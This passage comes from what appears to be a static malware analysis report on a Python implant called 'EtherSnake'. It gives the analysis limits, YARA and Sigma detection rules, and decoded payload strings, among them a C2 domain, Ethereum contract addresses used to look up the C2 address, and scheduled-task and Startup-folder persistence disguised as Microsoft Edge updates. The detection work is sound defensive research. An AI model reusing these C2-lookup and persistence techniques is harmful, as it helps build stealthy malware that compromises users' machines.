HTTPS POST JSON-RPC:
  eth_call with calldata beginning 0x7d434425000000000000000000000000eb7d120ea01d624e4fc8d3cf8e90595d55083d06
  fan-out across the nine listed public Ethereum RPC hosts
```

### 8.4 Memory / Script Behavior

```text
Python process memory strings:
  X-Bot-Type
  eth_call
  0x7d434425
  MicrosoftEdgeUpdateTask
  svchost_py.log
  0x41179162599919ad4eadcabc2cfefc1133269c2c
  0xeb7d120ea01D624e4FC8D3CF8e90595d55083D06
  28e87a30-1457-4d94-93bb-d3c9a3bfe030

Repeated exec() of Python source fetched over HTTPS; background 60/300 s timers;
task code can spawn child processes and HTTP requests via exposed helpers.
```

Starter YARA and Sigma rules are included inline in Section 10.

---

## 9. Limitations / Confidence

```text
No dynamic execution performed per scope.
No C2, RPC, or smart-contract queries made.
Actual contract-returned C2 URL is unknown and may differ from fallback domain.
Actual Ac2cwRJF6zPS.bin was absent; its hash is derived from a0501...py.
Remote tasking code is not in the sample; it is fetched at runtime.
Attribution to EtherRAT/DPRK not independently established from these files.
Shared benign infrastructure: python.org and public Ethereum RPC providers.
Randomized per-host names: install dir, config filename, bot UUID, task suffix.
```

| Aspect | Confidence |
|---|---|
| Execution chain and file role mapping | High — direct from `.cmd`, `.vbs`, loader, payload |
| Payload functionality | High — full plaintext payload statically deobfuscated |
| Blockchain selector/signature match | High — Keccak-256 matches `getString(address)` |
| Derived `.bin` hash | Medium — assumes `a0501...py` is exact payload plaintext |
| Live contract value / tasking behavior | Unknown without controlled dynamic analysis |

---

## 10. Starter Detection Rules

### 10.1 YARA

```yara
rule EtherSnake_Stage1_CMD_Launcher
{
    meta:
        description = "EtherSnake staged installer .cmd (Python runtime download + hidden VBS launch)"
        hash_sha256 = "3aaaa49a0c4b139a8098b27dba31235571f68b32d96e25669e7febe6c82976d9"
        date = "2026-12-17"
    strings:
        $s1 = "KCt9KhlN_cRwsd5hoFE_Finalize.log" ascii wide
        $s2 = "run1w7zzg.vbs" ascii wide
        $s3 = "xBoInRMFWK.py" ascii wide
        $s4 = "Ac2cwRJF6zPS.bin" ascii wide
        $s5 = "ConfigEngine.exe" ascii wide
        $s6 = "POSTCFG" ascii wide
        $s7 = "python-3.12.3-embed-amd64" ascii wide
    condition:
        filesize < 1MB and 4 of them
}

rule EtherSnake_Stage2_VBS_Launcher
{
    meta:
        description = "EtherSnake hidden WScript launcher helper"
        hash_sha256 = "61d6b309d9774d13d632322816260e082f96293087333e7a379310e7b0796be0"
        date = "2026-12-17"
    strings:
        $a = "shellHostvm" ascii wide
        $b = "WScript.Arguments(0)" ascii wide
        $c = "WScript.Arguments(1)" ascii wide
        $d = "CLng(0), False" ascii wide
    condition:
        filesize < 100KB and all of them
}

rule EtherSnake_Stage3_Python_Loader
{
    meta:
        description = "EtherSnake 383-byte XOR Python loader (xBoInRMFWK.py)"
        hash_sha256 = "905e2e48e90e0d4aa332e7c39e9d7a41407fdc5bc78bad14c46294ec5c08b784"
        date = "2026-12-17"
    strings:
        $k = "bca3b8ea6998a00e27e157e9d9b10d379c08edf0064c24b2689e4b9023b82e97" ascii nocase
        $f = "Ac2cwRJF6zPS.bin" ascii
        $x = "exec(bytes(_p).decode('utf-8'))" ascii
        $y = "(_e[_i]^_k[_i%len(_k)]^(_i&0xFF))&0xFF" ascii
    condition:
        filesize < 100KB and 3 of them
}

rule EtherSnake_Stage4_Payload_Obfuscated
{
    meta:
        description = "EtherSnake Python implant source with _al3 string-table obfuscation"
        hash_sha256 = "a0501b667a166efa07bfa4f376d24e97948c68661a13e37ce6a6029edcbee0aa"
        date = "2026-12-17"
    strings:
        $a = "def _al3(_i):" ascii
        $b = "_k=bytes([168,67,114,29,182,56,60,42,133,46,99,212,206,161,119,65,81,38,221,235,51,166,81])" ascii
        $c = "exec(code, exec_globals)" ascii
        $d = "def _af8():" ascii
        $e = "def _n6(code):" ascii
        $f = "MicrosoftEdgeUpdateTask" ascii
    condition:
        filesize < 200KB and $a and $b and 1 of ($c, $d, $e, $f)
}

rule EtherSnake_Stage4_Payload_Decrypted
{
    meta:
        description = "EtherSnake/EtherRAT-style Python implant, deobfuscated or in memory"
        date = "2026-12-17"
    strings:
        $a = "X-Bot-Type" ascii
        $b = "0x7d434425" ascii nocase
        $c = "0x41179162599919ad4eadcabc2cfefc1133269c2c" ascii nocase
        $d = "october28floor.eastus.cloudapp.azure.com" ascii
        $e = "MicrosoftEdgeUpdateTask" ascii
        $f = "svchost_py.log" ascii
        $g = "Blockchain fetch failed, using proxies" ascii
        $h = "28e87a30-1457-4d94-93bb-d3c9a3bfe030" ascii
        $i = "0xeb7d120ea01D624e4FC8D3CF8e90595d55083D06" ascii nocase
        $j = "Ac2cwRJF6zPS.bin" ascii
    condition:
        filesize < 200KB and 5 of them
}
```

### 10.2 Sigma

```yaml
title: EtherSnake Hidden Python Launch Through WScript and Renamed Runtime
id: 3f4e2c1a-7b6d-4c8e-9a10-1d2e3f4a5b6c
status: experimental
description: Detects the EtherSnake launcher chain where WScript.exe starts a renamed Python embeddable runtime (ConfigEngine.exe) that loads xBoInRMFWK.py.
references:
    - local sample analysis 2026-12-17
author: OpenCode static analysis
date: 2026/12/17
logsource:
    category: process_creation
    product: windows
detection:
    selection_parent:
        ParentImage|endswith: '\WScript.exe'
    selection_child:
        Image|endswith: '\ConfigEngine.exe'
    selection_cmdline:
        CommandLine|contains|all:
            - 'xBoInRMFWK.py'
    condition: selection_parent and selection_child and selection_cmdline
fields:
    - ParentImage
    - Image
    - CommandLine
    - User
level: high

---
title: EtherSnake ONLOGON Scheduled Task Masquerading as Microsoft Edge Update
id: 6c5b4a39-2e1f-4d7c-8b9a-0c1d2e3f4a5b
status: experimental
description: Detects schtasks.exe creating an ONLOGON task named MicrosoftEdgeUpdateTask<hex> that launches Python on xBoInRMFWK.py.
references:
    - local sample analysis 2026-12-17
author: OpenCode static analysis
date: 2026/12/17
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        Image|endswith: '\schtasks.exe'
    selection_create:
        CommandLine|contains: '/Create'
    selection_taskname:
        CommandLine|re: '(?i)MicrosoftEdgeUpdateTask[0-9a-f]{4}'
    selection_onlogon:
        CommandLine|contains: 'ONLOGON'
    selection_payload:
        CommandLine|contains|all:
            - 'ConfigEngine.exe'
            - 'xBoInRMFWK.py'
    condition: all of them
fields:
    - Image
    - CommandLine
    - ParentImage
    - User
level: high

---
title: EtherSnake Startup Folder Command Script Masquerading as Microsoft Edge Update
id: 1a2b3c4d-5e6f-4a7b-8c9d-0e1f2a3b4c5d
status: experimental
description: Detects creation of MicrosoftEdgeUpdate.cmd in the user Startup folder or a random 8-hex *_svc.cmd shim in a user-writable directory.
references:
    - local sample analysis 2026-12-17
author: OpenCode static analysis
date: 2026/12/17
logsource:
    category: file_event
    product: windows
detection:
    selection_startup:
        TargetFilename|endswith: '\Microsoft\Windows\Start Menu\Programs\Startup\MicrosoftEdgeUpdate.cmd'
    selection_svccmd:
        TargetFilename|re: '(?i)\\[0-9a-f]{8}_svc\.cmd$'
    condition: selection_startup or selection_svccmd
fields:
    - TargetFilename
    - Image
    - User
level: high
```

---

## Appendix A — Decoded Stage 4 Strings (All 161)

All 161 decoded entries (format `index: decoded-string`):

```text
0: https://october28floor.eastus.cloudapp.azure.com
1: 28e87a30-1457-4d94-93bb-d3c9a3bfe030
2: 0x41179162599919ad4eadcabc2cfefc1133269c2c
3: 0xeb7d120ea01D624e4FC8D3CF8e90595d55083D06
4: https://eth.drpc.org
5: https://0xrpc.io/eth
6: https://eth.api.pocket.network
7: https://mainnet.gateway.tenderly.co
8: https://rpc.flashbots.net/fast
9: https://rpc.mevblocker.io
10: https://eth-mainnet.public.blastapi.io
11: https://ethereum-rpc.publicnode.com
12: https://eth.merkle.io
13: Windows
14: LOCALAPPDATA
15: USERPROFILE
16: AppData
17: Local
18: Microsoft
19: Windows
20: Programs
21: Packages
22: Google
23: Services
24: Components
25: Assemblies
26: Extensions
27: Modules
28: py
29: COMPUTERNAME
30: USERNAME
31: py
32: XDG_DATA_HOME
33: .local
34: share
35: app
36: cache
37: lib
38: data
39: run
40: services
41: modules
42: core
43: system
44: runtime
45: USER
46: LOGNAME
47: py
48: py:
49: APPDATA
50: svchost_py.log
51: %Y-%m-%d %H:%M:%S
52: py0
53: py0
54: scriptFile
55: py0
56: py0
57: APPDATA
58: .py_bot_id
59: py0
60: py0
61: 0x7d434425
62: 0x
63: 0x
64: 0x
65: utf-8
66: jsonrpc
67: method
68: eth_call
69: params
70: to
71: data
72: latest
73: id
74: Content-Type
75: application/json
76: result
77: result
78: http://
79: https://
80: ws://
81: wss://
82: Blockchain disabled, using proxies
83: Fetching URL from blockchain...
84: Blockchain fetch failed, using proxies
85: Persistence already set
86: SystemRoot
87: _svc.cmd
88: APPDATA
89: Microsoft
90: Windows
91: Start Menu
92: Programs
93: Startup
94: MicrosoftEdgeUpdate.cmd
95: Startup CMD: 
96: MicrosoftEdgeUpdateTask
97: System32
98: schtasks.exe
99: /Create
100: /TN
101: /TR
102: /SC
103: ONLOGON
104: /RL
105: LIMITED
106: /F
107: task
108: cmd
109: startup
110: Persistence installed: 
111: GET
112: X-Bot-Type
113: python
114: Referer
115: __builtins__
116: __name__
117: __main__
118: __file__
119: os
120: sys
121: json
122: time
123: hashlib
124: base64
125: uuid
126: subprocess
127: platform
128: threading
129: struct
130: random
131: string
132: ssl
133: socket
134: socket
135: _ssl_ctx
136: log
137: SERVER_URL
138: BOT_ID
139: BUILD_ID
140: INSTALL_DIR
141: http_request
142: SHARED
143: Task executed
144: png
145: jpg
146: gif
147: css
148: ico
149: webp
150: id
151: token
152: key
153: utf-8
154: replace
155: //
156: timeout
157: timed out
158: Blockchain URL lost, falling back to proxies
159: Refreshing blockchain URL...
160: Main loop started
```
